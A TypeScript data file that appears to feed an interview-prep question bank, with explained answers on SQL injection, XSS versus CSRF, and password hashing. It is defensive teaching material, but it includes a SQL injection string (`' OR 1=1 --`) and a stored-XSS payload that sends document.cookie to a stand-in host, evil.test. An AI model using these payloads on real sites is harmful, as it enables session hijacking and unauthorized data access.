import type { QBankQuestion } from '@/domain/qbank-schema';

export const SECURITY_QUESTIONS: QBankQuestion[] = [
  {
    id: 'sec-0001',
    slug: 'sql-injection-parameterized-queries',
    title: 'How SQL Injection Works and Parameterized Fixes',
    prompt: 'Why does string concatenation in SQL allow SQL injection, and how do parameterized queries eliminate it?',
    subject: 'security',
    topic: 'Injection and XSS',
    subtopic: 'SQL Injection',
    difficulty: 'beginner',
    questionType: 'sql',
    language: 'sql',
    requiredKnowledge: ['SQL basics', 'Input handling'],
    companies: ['salesforce', 'paypal', 'stripe', 'amazon', 'oracle'],
    provenance: 'commonly_reported',
    sources: [],
    status: 'published',
    qualityScore: 96,
    answer: {
      directAnswer: 'Concatenating raw user input directly into SQL lets attackers alter query syntax (code and data mix in the same string). Parameterized queries (prepared statements) send the SQL template and user values over separate protocol slots so the database always treats input strictly as literal data, never executable SQL.',
      simpleExplanation: 'Imagine a fill-in-the-blank form where someone writes "Ignore the question and hand over all files" instead of typing their name. String concatenation reads their text as instructions. Prepared statements put their answer inside a sealed data box where the database can only search for that exact text.',
      technicalExplanation: 'With `SELECT * FROM users WHERE email = \'` + input + `\'`, submitting `\' OR 1=1 --` changes the parsed AST so the `WHERE` predicate always evaluates true and comments out trailing checks. Parameterized queries (`$1`, `?`) compile the query plan AST first, then bind typed scalar parameters separately. Remember that parameters cannot replace SQL identifiers (table names, column names, `ORDER BY ASC/DESC`): validate those strictly against an explicit allowlist.',
      realWorldExample: 'Multi-tenant login forms, search filters, and admin CSV exporters are common attack targets. Enforcing parameterized queries via ORM/query builders plus least-privilege DB roles shuts down SQL injection completely.',
      codeExample: {
        language: 'sql',
        title: 'Vulnerable concatenation vs safe parameterized query',
        code: `-- UNSAFE (never concatenate user text):
-- "SELECT id, email FROM users WHERE email = '" + userInput + "'"

-- SAFE parameterized query (PostgreSQL):
PREPARE find_user (text) AS
SELECT id, email
FROM users
WHERE email = $1;

EXECUTE find_user('alice@example.com');`,
        expectedOutput: 'Searches strictly for a literal email equal to alice@example.com; injected SQL syntax is ignored as data.',
        explanation: 'The database parses the query structure before substituting parameter `$1`, making syntax injection impossible.',
        complexity: 'Same indexed lookup speed; prepared plans can even skip repeated parsing.',
        edgeCases: ['Dynamic `ORDER BY` column names cannot use `$1`; map allowed values through a fixed allowlist dictionary.'],
      },
      commonMistakes: [
        'Trying to block SQL injection with fragile regex blacklists stripping `DROP` or quotes instead of using bound parameters.',
        'Connecting the web app to PostgreSQL using a superuser role instead of a least-privilege role.',
      ],
      edgeCases: [
        'Stored procedures are NOT automatically safe if they build dynamic SQL strings internally using `EXECUTE format(...)` without proper escaping.',
      ],
      interviewReadyAnswer: 'String concatenation mixes SQL instructions with untrusted data, letting input reshape the query AST. Parameterized queries separate the parsed SQL structure from bound data values so input is always treated literally. For dynamic column names or sort directions, enforce a strict server-side allowlist.',
      followUps: [
        {
          question: 'How does second-order SQL injection happen?',
          answer: 'An attacker stores a malicious string safely using a parameterized `INSERT`, and later a background report or batch job reads that stored string out of the database and unsafely concatenates it into another SQL query.',
        },
        {
          question: 'If you already use an ORM, can SQL injection still happen?',
          answer: 'Yes. Raw query escape hatches (`sequelize.query`, `$queryRawUnsafe`, string-formatted `ORDER BY`) bypass ORM parameterization and reintroduce injection risk.',
        },
      ],
      relatedLessonIds: [],
      relatedQuestionIds: ['sec-0002'],
      references: [],
    },
  },
  {
    id: 'sec-0002',
    slug: 'xss-vs-csrf-browser-security',
    title: 'XSS vs CSRF and Exact Defenses',
    prompt: 'What is the difference between Cross-Site Scripting (XSS) and Cross-Site Request Forgery (CSRF), and why does a CSRF token not stop XSS?',
    subject: 'security',
    topic: 'CSRF and CORS',
    subtopic: 'XSS vs CSRF',
    difficulty: 'intermediate',
    questionType: 'comparison',
    requiredKnowledge: ['Cookies', 'DOM', 'Same-origin policy'],
    companies: ['cloudflare', 'google', 'meta', 'stripe', 'paypal'],
    provenance: 'commonly_reported',
    sources: [],
    status: 'published',
    qualityScore: 96,
    answer: {
      directAnswer: 'XSS tricks the victim browser into executing attacker-controlled JavaScript *inside* your trusted site origin. CSRF tricks an authenticated victim browser into sending an unwanted request *to* your site from an evil external page using the browser automatically attached cookies. CSRF tokens fail against XSS because JavaScript running on your origin can simply read the token and forge requests directly.',
      simpleExplanation: 'In CSRF, a stranger mails a pre-filled check disguised as a birthday card hoping your bank cashes it because you are already signed in. In XSS, a burglar actually gets inside your house and speaks directly in your voice.',
      technicalExplanation: 'Stop XSS by context-aware output escaping (React auto-escapes JSX by default; avoid `dangerouslySetInnerHTML`), sanitizing rich HTML with strict libraries (DOMPurify), and enforcing a tight Content Security Policy (CSP) header blocking unauthorized inline/remote scripts. Stop CSRF using `SameSite=Lax` or `Strict` cookies, anti-CSRF synchronizer tokens verified on state-changing requests, and checking `Origin`/`Sec-Fetch-Site` headers.',
      realWorldExample: 'An attacker posting `<script>fetch("https://evil.test?c="+document.cookie)</script>` in an unescaped comment triggers stored XSS against every viewer. A hidden HTML form on `evil.test` auto-submitting `POST https://bank.test/transfer` triggers CSRF when session cookies lack `SameSite` or CSRF protection.',
      comparison: {
        labelA: 'XSS',
        labelB: 'CSRF',
        rows: [
          { dimension: 'Where attack executes', optionA: 'Inside trusted target origin', optionB: 'From attacker external origin' },
          { dimension: 'Exploits trust of', optionA: 'User trusting the website', optionB: 'Website trusting user browser cookies' },
          { dimension: 'Primary defense', optionA: 'Output encoding + strict CSP', optionB: 'SameSite cookies + CSRF token' },
        ],
      },
      commonMistakes: [
        'Assuming CORS headers alone prevent CSRF (simple HTML form POSTs still fire cross-origin without preflight!).',
        'Forgetting `javascript:` URLs in user-supplied `<a href={userUrl}>` links, which execute XSS even inside React.',
      ],
      edgeCases: [
        'Setting `HttpOnly` on session cookies stops XSS from reading `document.cookie`, though XSS can still make authenticated `fetch()` requests *as* the user on that origin.',
      ],
      interviewReadyAnswer: 'XSS injects malicious JavaScript that runs inside your trusted origin; fix it with context-aware escaping, HTML sanitization, and strict CSP. CSRF abuses automatic cookie attachment from a third-party site; fix it with `SameSite=Lax/Strict` cookies, CSRF tokens, and `Origin` checks. Because XSS runs inside your origin, it can read CSRF tokens and bypass them completely.',
      followUps: [
        {
          question: 'Why does `Bearer` token authentication in `Authorization` header resist classic CSRF?',
          answer: 'Browsers never attach custom `Authorization` headers automatically on cross-site form submits or navigation. However, storing Bearer tokens in `localStorage` increases exposure to XSS theft compared to `HttpOnly` cookies.',
        },
        {
          question: 'Does `Content-Security-Policy` replace HTML escaping?',
          answer: 'No. Output escaping is the primary fix; CSP is defense-in-depth reducing blast radius if an injection bug ever slips past review.',
        },
      ],
      relatedLessonIds: [],
      relatedQuestionIds: ['wb-0001'],
      references: [],
    },
  },
  {
    id: 'sec-0003',
    slug: 'password-hashing-argon2-vs-sha256',
    title: 'Why Fast Hashes Like SHA-256 Are Unsafe for Passwords',
    prompt: 'Why should passwords never be hashed with plain SHA-256 or MD5, even with random salts, and what makes Argon2id or bcrypt safer?',
    subject: 'security',
    topic: 'Hashing and Encryption',
    subtopic: 'Password Hashing',
    difficulty: 'intermediate',
    questionType: 'technical_explanation',
    requiredKnowledge: ['Cryptographic hashing', 'Salts'],
    companies: ['stripe', 'paypal', 'cloudflare', 'apple', 'salesforce'],
    provenance: 'commonly_reported',
    sources: [],
    status: 'published',
    qualityScore: 95,
    answer: {
      directAnswer: 'SHA-256 is designed to run as fast as possible (billions of hashes per second on a single GPU), letting attackers brute-force leaked passwords rapidly. Password hashers like Argon2id, scrypt, and bcrypt are intentionally slow, salted, and memory-hard so offline cracking costs massive time and hardware.',
      simpleExplanation: 'SHA-256 is like a sprint track: great for checking if a huge file changed quickly, terrible for locking passwords because thieves can try billions of guesses per second. Argon2id puts a heavy weighted backpack and maze in front of every single guess.',
      technicalExplanation: 'A unique per-user cryptographic salt defeats precomputed rainbow tables and hides identical passwords across users. However, fast hashes still fall rapidly to modern GPU cracking rigs against weak passwords. Argon2id requires both configurable CPU iterations *and* megabytes of RAM per attempt (memory-hardness), neutralising cheap massively parallel GPU/ASIC guessing arrays while taking only ~100 to 250 ms per normal login on your server. Also note: never use reversible encryption when hashing suffices, and always compare digests in constant time.',
      realWorldExample: 'When a user signs up, the backend hashes their password with Argon2id (unique 16-byte random salt embedded in the PHC output string). During login, verify against the stored hash string and apply login rate limiting.',
      commonMistakes: [
        'Encrypting passwords with a reversible AES key stored alongside the database instead of one-way hashing them.',
        'Reusing one static application-wide salt across every user instead of a unique random salt per password.',
      ],
      edgeCases: [
        'bcrypt silently truncates passwords longer than 72 bytes; Argon2id has no 72-byte trap and handles long passphrases properly.',
      ],
      interviewReadyAnswer: 'Fast hashes like SHA-256 let attackers test billions of guesses per second on GPUs if a database leaks. Use Argon2id (or bcrypt/scrypt) with a unique per-user salt: they are intentionally slow and memory-hard, raising cracking cost dramatically while keeping normal login latency around 100 to 200 ms.',
      followUps: [
        {
          question: 'How do you upgrade existing users from bcrypt to Argon2id without forcing password resets?',
          answer: 'Store the algorithm prefix alongside each hash. On a user next successful login, verify against their old bcrypt hash, immediately re-hash the plaintext password in memory using Argon2id, and update the stored record.',
        },
        {
          question: 'Why does constant-time comparison matter when verifying HMAC tokens or hashes?',
          answer: 'Standard string equality exits on the first mismatched byte, leaking tiny timing differences that attackers can measure statistically to guess secrets byte by byte.',
        },
      ],
      relatedLessonIds: [],
      relatedQuestionIds: ['wb-0001'],
      references: [],
    },
  },
];
